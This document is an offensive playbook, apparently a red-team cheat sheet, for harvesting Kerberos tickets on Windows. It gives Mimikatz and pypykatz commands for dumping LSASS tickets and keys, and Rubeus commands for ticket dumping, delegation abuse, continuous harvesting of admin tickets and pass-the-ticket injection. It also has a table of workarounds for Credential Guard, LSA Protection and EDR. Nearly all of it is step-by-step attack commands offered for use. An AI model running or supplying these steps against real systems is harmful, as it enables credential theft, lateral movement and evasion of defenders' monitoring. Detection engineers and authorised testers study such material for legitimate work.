# Harvesting Kerberos Tickets from Windows

## Native ticket triage with klist

**When to use:** First step on any Windows host before escalating — confirms the current logon session already holds a TGT or cached service tickets, and tells you whether ticket dumping is even necessary.

**Preconditions:** Windows host with Kerberos auth; no elevation required for the current session.

```bash
klist
klist tgt
klist sessions
```

1. Run `klist` to list cached tickets for the current logon session.
2. Run `klist tgt` to confirm a TGT is present and its expiry.
3. Run `klist sessions` to enumerate session contexts.
4. If the current session already has sufficient material, stop here — do not touch LSASS.

Note: `klist` does not export ticket files; it is read-only triage.

## Mimikatz live LSASS extraction

**When to use:** Fastest path to full ticket material when you can read LSASS, or when you have an offline LSASS minidump.

**Preconditions:** Admin/SYSTEM rights for live LSASS access; `privilege::debug` must succeed. Works against offline minidumps without touching `lsass.exe` again.

```bash
# Live LSASS access
privilege::debug
sekurlsa::tickets /export
sekurlsa::ekeys

# Parse an offline dump instead of reading lsass.exe again
sekurlsa::minidump C:\Temp\lsass.dmp
sekurlsa::tickets /export
```

1. In the Mimikatz console, run `privilege::debug` to enable SeDebugPrivilege. If it fails, escalate or use another technique.
2. Run `sekurlsa::tickets /export` to write `.kirbi` files to the current directory.
3. Run `sekurlsa::ekeys` to dump Kerberos/AES key material — usable for pass-the-hash/pass-the-key workflows even when full ticket extraction is blocked.
4. For offline analysis, point `sekurlsa::minidump` at the `.dmp` file, then re-run the export command.

## Rubeus triage and targeted ticket dumping

**When to use:** Preferred first choice — triage before dumping, works without elevation for the current session, and allows LUID-scoped extraction instead of bulk dumping.

**Preconditions:** .NET-enabled host; elevation required to enumerate other users' and machine-account sessions.

```bash
# Quick recon first: list LUID, username, service and expiry
.\Rubeus.exe triage
.\Rubeus.exe logonsession

# Dump only the interesting tickets
.\Rubeus.exe dump /service:krbtgt /nowrap
.\Rubeus.exe dump /luid:0x3e7 /service:krbtgt /nowrap   # SYSTEM / machine-account context
.\Rubeus.exe dump /luid:0x3e4 /nowrap                  # NETWORK SERVICE
.\Rubeus.exe dump /luid:0x3e5 /nowrap                  # LOCAL SERVICE
```

1. Run `.\Rubeus.exe triage` to list LUID, username, service, and expiry for visible sessions.
2. Run `.\Rubeus.exe logonsession` to enumerate accessible logon sessions.
3. Run `.\Rubeus.exe dump /service:krbtgt /nowrap` to extract the krbtgt TGT only.
4. Identify the LUID of the target context from triage output, then dump with `/luid:0x<hex> /nowrap`.

| Execution level | Sessions visible |
|---|---|
| Non-elevated | Current user's logon session only |
| Elevated | All users, service logons, and machine-account tickets |

## TGT delegation fallback (no LSASS access, no elevation)

**When to use:** You cannot open LSASS but can execute code as the victim user. Abuses the Kerberos delegation/GSS-API flow to recover the current user's TGT without elevation.

**Preconditions:** Valid user context; user delegation permitted to the target SPN; no admin rights needed.

```bash
.\Rubeus.exe tgtdeleg /nowrap
.\Rubeus.exe tgtdeleg /outfile:user_tgt.kirbi
```

1. Run `.\Rubeus.exe tgtdeleg /nowrap` to display the TGT.
2. Add `/outfile:user_tgt.kirbi` to save the ticket to disk.

## Continuous ticket monitoring and harvesting

**When to use:** Long-lived access on a workstation where new logons (e.g. admin sessions) appear over time; avoids a single noisy bulk dump.

**Preconditions:** Local execution on the target; sufficient rights to read other sessions' tickets for full value.

```bash
.\Rubeus.exe monitor /filteruser:*admin* /interval:30 /nowrap
.\Rubeus.exe harvest /filteruser:svc_* /outdir:C:\ProgramData\tickets
```

1. Run `monitor` with a username filter and `/interval:30` to capture tickets as they appear.
2. Run `harvest` with `/outdir:` to write harvested `.kirbi` files to a directory.

## Isolated ticket injection into a sacrificial session

**When to use:** Injecting a stolen TGT without overwriting your current ticket cache.

**Preconditions:** Ticket file (`.kirbi`) already in hand; elevation for cross-user LUID use.

```bash
.\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe
.\Rubeus.exe ptt /ticket:C:\Temp\admin.kirbi /luid:0xA1234
```

1. Run `createnetonly` and record the LUID it prints for the spawned sacrificial session.
2. Run `ptt` with `/luid:<that LUID>` to inject the ticket into that session only, leaving your own TGT intact.

## Offline LSASS minidump parsing with pypykatz

**When to use:** EDR or LSASS-as-PPL makes repeated live access too noisy — export one full-memory dump and parse off-host.

**Preconditions:** Ability to capture a full LSASS dump once (e.g. via a dumper or debugger with SeDebugPrivilege); `pypykatz` installed off-host.

```bash
pypykatz lsa minidump lsass.dmp -k tickets/
```

1. Capture the dump to `lsass.dmp`.
2. Run `pypykatz lsa minidump lsass.dmp -k tickets/` to extract `.kirbi` files into `tickets/`.
3. Move the extracted tickets to the operator machine for further use.

## Modern Windows (Windows 11 / Server 2025) adaptations

**When to use:** Credential Guard or LSASS protected process (PPL) is enabled and live-LSASS dumping fails.

**Preconditions:** Applies to recent builds with LSA Protection / Credential Guard.

Observed behaviour and corresponding adjustments:

| Symptom | Adjustment |
|---|---|
| TGT extraction fails first, service tickets still present | Target specific LUIDs instead of bulk dumping |
| Credential Guard blocks live LSASS access | Fall back to `tgtdeleg`, offline minidump parsing, or `sekurlsa::ekeys` |
| LSA Protection makes LSASS unreadable | Use sacrificial-session injection rather than overwriting the current ticket cache |
| Live access too noisy for EDR | Export a single dump and parse off-host with pypykatz |

1. Expect TGT extraction to fail first under Credential Guard while service tickets remain usable.
2. Prefer LUID-scoped dumps over bulk collection.
3. Fall back in this order: `tgtdeleg` → offline minidump parsing → `sekurlsa::ekeys`.
